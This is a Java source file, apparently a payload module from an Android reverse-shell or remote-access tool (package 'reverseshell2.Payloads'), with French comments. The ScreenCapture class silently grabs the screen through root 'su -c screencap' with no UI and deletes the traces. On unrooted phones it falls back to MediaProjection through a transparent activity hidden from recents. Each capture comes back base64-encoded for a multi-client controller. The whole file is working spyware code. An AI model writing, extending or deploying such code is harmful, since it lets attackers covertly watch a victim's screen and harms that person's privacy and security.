package com.example.reverseshell2.Payloads;

import android.content.Context;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.util.Base64;
import android.util.DisplayMetrics;
import android.util.Log;
import android.view.WindowManager;

import com.example.reverseshell2.ScreenshotActivity;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStream;
import java.nio.ByteBuffer;
import java.util.concurrent.atomic.AtomicBoolean;

/**
 * Capture d'ecran de l'appareil, compatible protocole multi-client.
 *
 * Deux methodes :
 *  1. Root (silencieuse, sans UI) : "su -c screencap -p <fichier>" dans le cache
 *     prive de l'app ; le fichier est lu puis supprime immediatement.
 *  2. Repli MediaProjection (appareil non root) : lance ScreenshotActivity qui
 *     affiche le dialogue de consentement systeme, capture une image unique via
 *     VirtualDisplay/ImageReader puis se ferme. Le resultat est renvoye en
 *     base64 (PNG) via callback, jamais ecrit dans le stockage partage.
 */
public class ScreenCapture {
    private static final String TAG = "ScreenCapture";
    private static final long ROOT_TIMEOUT_MS = 8000L;
    private static final long PROJECTION_TIMEOUT_MS = 5000L;

    public interface Callback {
        /** base64 PNG en cas de succes, sinon error decrit la cause. */
        void onResult(String base64, String error);
    }

    private static final AtomicBoolean BUSY = new AtomicBoolean(false);
    private static final Object PENDING_LOCK = new Object();
    private static volatile Callback pendingCallback = null;

    /**
     * Lance une capture d'ecran asynchrone. Le callback est toujours appele
     * exactement une fois (succes base64 ou erreur).
     */
    public static void capture(final Context context, final Callback callback) {
        if (context == null || callback == null) {
            return;
        }
        if (!BUSY.compareAndSet(false, true)) {
            callback.onResult(null, "capture deja en cours");
            return;
        }
        final Context app = context.getApplicationContext();
        Thread worker = new Thread(new Runnable() {
            @Override
            public void run() {
                String b64 = null;
                try {
                    b64 = captureWithRoot(app);
                } catch (Throwable t) {
                    Log.w(TAG, "capture root indisponible: " + t);
                }
                if (b64 != null && !b64.isEmpty()) {
                    BUSY.set(false);
                    callback.onResult(b64, null);
                    return;
                }
                // Repli non-root : consentement systeme via une activite transparente.
                new Handler(Looper.getMainLooper()).post(new Runnable() {
                    @Override
                    public void run() {
                        try {
                            synchronized (PENDING_LOCK) {
                                pendingCallback = callback;
                            }
                            Intent i = new Intent(app, ScreenshotActivity.class);
                            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK
                                    | Intent.FLAG_ACTIVITY_NO_ANIMATION
                                    | Intent.FLAG_ACTIVITY_EXCLUDE_FROM_RECENTS);
                            app.startActivity(i);
                        } catch (Throwable t) {
                            Log.w(TAG, "lancement consentement impossible: " + t);
                            synchronized (PENDING_LOCK) {
                                pendingCallback = null;
                            }
                            BUSY.set(false);
                            callback.onResult(null,
                                    "capture impossible (appareil non root et consentement inaccessible: "
                                            + t.getMessage() + ")");
                        }
                    }
                });
            }
        }, "screenshot-worker");
        worker.setDaemon(true);
        worker.start();
    }

    /** Appele par ScreenshotActivity quand le repli MediaProjection se termine. */
    public static void completeFromActivity(String base64, String error) {
        Callback cb;
        synchronized (PENDING_LOCK) {
            cb = pendingCallback;
            pendingCallback = null;
        }
        BUSY.set(false);
        if (cb == null) {
            return;
        }
        if (base64 != null && !base64.isEmpty()) {
            cb.onResult(base64, null);
        } else {
            cb.onResult(null, error == null ? "echec capture" : error);
        }
    }

    /* ------------------------------------------------------------------ */
    /* Methode 1 : root (screencap)                                       */
    /* ------------------------------------------------------------------ */
    private static String captureWithRoot(Context context) {
        File tmp = null;
        try {
            File cache = context.getCacheDir();
            if (cache == null) {
                return null;
            }
            if (!cache.exists()) {
                cache.mkdirs();
            }
            tmp = new File(cache, "sc_" + System.currentTimeMillis() + ".png");
            String path = tmp.getAbsolutePath();
            String quoted = "'" + path.replace("'", "'\\''") + "'";
            String[][] cmds = new String[][]{
                    {"su", "-c", "screencap -p " + quoted},
                    {"su", "0", "screencap", "-p", path},
                    {"/system/bin/screencap", "-p", path},
            };
            for (String[] cmd : cmds) {
                try {
                    if (tmp.exists()) {
                        tmp.delete();
                    }
                } catch (Throwable ignored) {
                }
                runQuiet(cmd, ROOT_TIMEOUT_MS);
                if (tmp.isFile() && tmp.length() > 8) {
                    byte[] data = readFile(tmp);
                    if (isPng(data)) {
                        return Base64.encodeToString(data, Base64.NO_WRAP);
                    }
                }
            }
            return null;
        } catch (Throwable t) {
            Log.w(TAG, "captureWithRoot: " + t);
            return null;
        } finally {
            if (tmp != null) {
                try {
                    tmp.delete();
                } catch (Throwable ignored) {
                }
            }
        }
    }

    private static int runQuiet(String[] cmd, long timeoutMs) {
        Process p = null;
        try {
            ProcessBuilder pb = new ProcessBuilder(cmd);
            pb.redirectErrorStream(true);
            p = pb.start();
            try {
                p.getOutputStream().close();
            } catch (Throwable ignored) {
            }
            final InputStream in = p.getInputStream();
            Thread drain = new Thread(new Runnable() {
                @Override
                public void run() {
                    try {
                        byte[] b = new byte[1024];
                        while (in.read(b) != -1) {
                            // vider le flux pour eviter tout blocage du processus
                        }
                    } catch (Throwable ignored) {
                    } finally {
                        try {
                            in.close();
                        } catch (Throwable ignored) {
                        }
                    }
                }
            }, "sc-drain");
            drain.setDaemon(true);
            drain.start();
            long deadline = System.currentTimeMillis() + timeoutMs;
            while (System.currentTimeMillis() < deadline) {
                try {
                    return p.exitValue();
                } catch (IllegalThreadStateException running) {
                    try {
                        Thread.sleep(50L);
                    } catch (InterruptedException ie) {
                        Thread.currentThread().interrupt();
                        break;
                    }
                }
            }
            return -1;
        } catch (Throwable t) {
            return -1;
        } finally {
            if (p != null) {
                try {
                    p.destroy();
                } catch (Throwable ignored) {
                }
            }
        }
    }

    private static byte[] readFile(File f) throws Exception {
        FileInputStream in = new FileInputStream(f);
        try {
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] buf = new byte[16384];
            int n;
            while ((n = in.read(buf)) != -1) {
                bos.write(buf, 0, n);
            }
            return bos.toByteArray();
        } finally {
            try {
                in.close();
            } catch (Throwable ignored) {
            }
        }
    }

    private static boolean isPng(byte[] data) {
        return data != null && data.length > 8
                && (data[0] & 0xFF) == 0x89
                && data[1] == 0x50
                && data[2] == 0x4E
                && data[3] == 0x47;
    }

    /* ------------------------------------------------------------------ */
    /* Methode 2 : MediaProjection (consentement systeme)                 */
    /* ------------------------------------------------------------------ */
    /**
     * Capture une image via MediaProjection. A appeler hors du thread UI.
     * Retourne {base64Png, null} en cas de succes, {null, message} sinon.
     */
    public static String[] captureProjection(Context context, int resultCode, Intent data) {
        MediaProjection mp = null;
        VirtualDisplay vd = null;
        ImageReader reader = null;
        MediaProjection.Callback mpCallback = null;
        try {
            MediaProjectionManager mpm = (MediaProjectionManager)
                    context.getSystemService(Context.MEDIA_PROJECTION_SERVICE);
            if (mpm == null) {
                return new String[]{null, "MediaProjection indisponible"};
            }
            mp = mpm.getMediaProjection(resultCode, data);
            if (mp == null) {
                return new String[]{null, "projection refusee par le systeme"};
            }

            WindowManager wm = (WindowManager) context.getSystemService(Context.WINDOW_SERVICE);
            if (wm == null) {
                return new String[]{null, "WindowManager indisponible"};
            }
            int width;
            int height;
            int dpi;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                android.graphics.Rect bounds = wm.getMaximumWindowMetrics().getBounds();
                width = bounds.width();
                height = bounds.height();
                dpi = context.getResources().getDisplayMetrics().densityDpi;
            } else {
                DisplayMetrics dm = new DisplayMetrics();
                wm.getDefaultDisplay().getRealMetrics(dm);
                width = dm.widthPixels;
                height = dm.heightPixels;
                dpi = dm.densityDpi;
            }
            if (width <= 0 || height <= 0) {
                return new String[]{null, "dimensions ecran invalides"};
            }

            final int w = width;
            final int h = height;
            final Object lock = new Object();
            final Image[] holder = new Image[1];
            final Handler mainHandler = new Handler(Looper.getMainLooper());

            reader = ImageReader.newInstance(w, h, PixelFormat.RGBA_8888, 2);
            reader.setOnImageAvailableListener(new ImageReader.OnImageAvailableListener() {
                @Override
                public void onImageAvailable(ImageReader r) {
                    Image img = null;
                    try {
                        img = r.acquireLatestImage();
                    } catch (Throwable ignored) {
                    }
                    if (img == null) {
                        return;
                    }
                    boolean keep = false;
                    synchronized (lock) {
                        if (holder[0] == null) {
                            holder[0] = img;
                            keep = true;
                            lock.notifyAll();
                        }
                    }
                    if (!keep) {
                        try {
                            img.close();
                        } catch (Throwable ignored) {
                        }
                    }
                }
            }, mainHandler);

            mpCallback = new MediaProjection.Callback() {
                @Override
                public void onStop() {
                }
            };
            mp.registerCallback(mpCallback, mainHandler);

            vd = mp.createVirtualDisplay("ebola-screen", w, h, dpi,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                    reader.getSurface(), null, mainHandler);

            Image image;
            synchronized (lock) {
                long deadline = System.currentTimeMillis() + PROJECTION_TIMEOUT_MS;
                while (holder[0] == null) {
                    long remaining = deadline - System.currentTimeMillis();
                    if (remaining <= 0) {
                        break;
                    }
                    try {
                        lock.wait(remaining);
                    } catch (InterruptedException ie) {
                        Thread.currentThread().interrupt();
                        break;
                    }
                }
                image = holder[0];
                holder[0] = null;
            }
            if (image == null) {
                return new String[]{null, "aucune image capturee (ecran eteint ou protege ?)"};
            }
            try {
                Image.Plane plane = image.getPlanes()[0];
                ByteBuffer buffer = plane.getBuffer();
                int pixelStride = plane.getPixelStride();
                int rowStride = plane.getRowStride();
                int rowPadding = rowStride - pixelStride * w;
                int bmpWidth = w + Math.max(0, rowPadding) / pixelStride;
                Bitmap raw = Bitmap.createBitmap(bmpWidth, h, Bitmap.Config.ARGB_8888);
                raw.copyPixelsFromBuffer(buffer);
                Bitmap bmp = raw;
                if (bmpWidth != w) {
                    bmp = Bitmap.createBitmap(raw, 0, 0, w, h);
                    raw.recycle();
                }
                ByteArrayOutputStream bos = new ByteArrayOutputStream();
                bmp.compress(Bitmap.CompressFormat.PNG, 100, bos);
                bmp.recycle();
                byte[] png = bos.toByteArray();
                if (!isPng(png)) {
                    return new String[]{null, "encodage image invalide"};
                }
                return new String[]{Base64.encodeToString(png, Base64.NO_WRAP), null};
            } finally {
                try {
                    image.close();
                } catch (Throwable ignored) {
                }
            }
        } catch (Throwable t) {
            Log.e(TAG, "captureProjection error", t);
            return new String[]{null, "erreur capture: " + t.getMessage()};
        } finally {
            if (vd != null) {
                try {
                    vd.release();
                } catch (Throwable ignored) {
                }
            }
            if (reader != null) {
                try {
                    reader.close();
                } catch (Throwable ignored) {
                }
            }
            if (mp != null) {
                if (mpCallback != null) {
                    try {
                        mp.unregisterCallback(mpCallback);
                    } catch (Throwable ignored) {
                    }
                }
                try {
                    mp.stop();
                } catch (Throwable ignored) {
                }
            }
        }
    }
}
